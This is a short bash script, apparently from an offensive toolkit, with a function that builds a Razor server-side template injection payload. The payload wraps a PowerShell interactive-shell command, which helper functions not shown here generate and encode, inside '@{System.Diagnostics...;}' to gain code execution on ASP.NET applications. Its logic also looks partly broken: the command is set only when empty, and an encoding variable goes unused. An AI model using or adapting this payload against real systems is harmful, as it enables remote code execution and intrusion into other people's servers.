#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

get_razor_ssti() {
    local encoding_type="process.start"
    if [[ -z $cmd ]]; then
        set_powershell_interactive_shell_memory
        cmd=$(encode_powershell "$cmd")
    fi
    local ssti="@{System.Diagnostics.$cmd;}"
    echo "$ssti"
}
